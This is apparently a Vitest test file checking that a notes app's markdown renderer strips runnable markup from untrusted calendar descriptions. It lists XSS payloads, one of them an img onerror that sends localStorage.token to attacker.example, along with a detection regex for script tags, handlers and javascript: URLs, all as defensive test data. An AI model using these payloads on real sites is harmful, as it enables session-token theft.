import { describe, expect, it, vi } from 'vitest';

// The real module reads `window.location`, which a node test has none of.
vi.mock('@/api-url', () => ({
    apiUrl: 'https://mory.invalid/api/',
    apiFilesUrl: 'https://mory.invalid/api/files/',
}));

import { renderMarkdown } from '@/markdown';

// What makes markup run: a script, a handler, a URL that is a script, or a document of its own.
const RUNNABLE = /<script|<iframe|<object|<embed|\son[a-z]+=|javascript:/i;

describe('renderMarkdown', () => {
    // A subscribed calendar's description is someone else's text, rendered inside mory where the
    // session token is in reach of anything that runs.
    it.each([
        '<img src="x" onerror="fetch(\'https://attacker.example/\' + localStorage.token)">',
        '<script>alert(1)</script>',
        '<a href="javascript:alert(1)">join</a>',
        '[join](javascript:alert(1))',
        '<svg><a href="javascript:alert(1)"><text>join</text></a></svg>',
        '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
        '<object data="javascript:alert(1)"></object>',
        '<form><button formaction="javascript:alert(1)">join</button></form>',
    ])('renders untrusted %s with nothing that runs', async (attack) => {
        const html = String(await renderMarkdown(attack, { untrusted: true }));
        expect(html).not.toMatch(RUNNABLE);
    });

    it('keeps the markup a feed formats its descriptions with', async () => {
        const html = String(await renderMarkdown(
            'Join <a href="https://meet.example/x">the call</a><br><b>Bring</b> the [agenda](https://example.com/a).',
            { untrusted: true },
        ));
        expect(html).toContain('<a href="https://meet.example/x" referrerpolicy="no-referrer">the call</a>');
        expect(html).toContain('<br>');
        expect(html).toContain('<b>Bring</b>');
        expect(html).toContain('<a href="https://example.com/a" referrerpolicy="no-referrer">agenda</a>');
    });

    // An image loads as the description opens, and sent with the page's address told whoever wrote
    // it where this mory is.
    it('sends the address of no page someone else\'s markup is shown in', async () => {
        const html = String(await renderMarkdown(
            '<img src="https://attacker.example/p.png"> ![pixel](//attacker.example/q.png) [agenda](https://example.com/a)',
            { untrusted: true },
        ));
        expect(html.match(/<img [^>]*referrerpolicy="no-referrer"/g)).toHaveLength(2);
        expect(html).toMatch(/<a href="https:\/\/example.com\/a" referrerpolicy="no-referrer">agenda<\/a>/);

        const own = String(await renderMarkdown('![photo](https://example.com/p.png)'));
        expect(own).not.toContain('referrerpolicy');
    });

    it('leaves an untrusted mermaid diagram as the code it was written as', async () => {
        const html = String(await renderMarkdown('```mermaid\ngraph TD\n    A-->B\n```', { untrusted: true }));
        expect(html).toContain('language-mermaid');
        expect(html).not.toContain('<svg');
    });

    // The user's own raw HTML is a feature of their notes, and stays one.
    it('renders the raw HTML of a note as written', async () => {
        const html = String(await renderMarkdown('<span style="color: red">red</span>'));
        expect(html).toContain('<span style="color: red">red</span>');
    });

    it('gives each link the address the caller makes of it', async () => {
        const linkHref = (href: string) => href.startsWith('/') ? `/app/note${href}` : undefined;
        const html = String(await renderMarkdown(
            '[Markdown](/a.md) <a href="/b.md">raw</a> [away](https://example.com/c.md) ![image](/d.png)',
            { linkHref },
        ));
        expect(html).toContain('<a href="/app/note/a.md">Markdown</a>');
        expect(html).toContain('<a href="/app/note/b.md">raw</a>');
        expect(html).toContain('<a href="https://example.com/c.md">away</a>');
        expect(html).toContain('src="/d.png"');
    });

    it('leaves the links as written for a caller that makes no address of them', async () => {
        const html = String(await renderMarkdown('[Markdown](/a.md)'));
        expect(html).toContain('<a href="/a.md">Markdown</a>');
    });
});
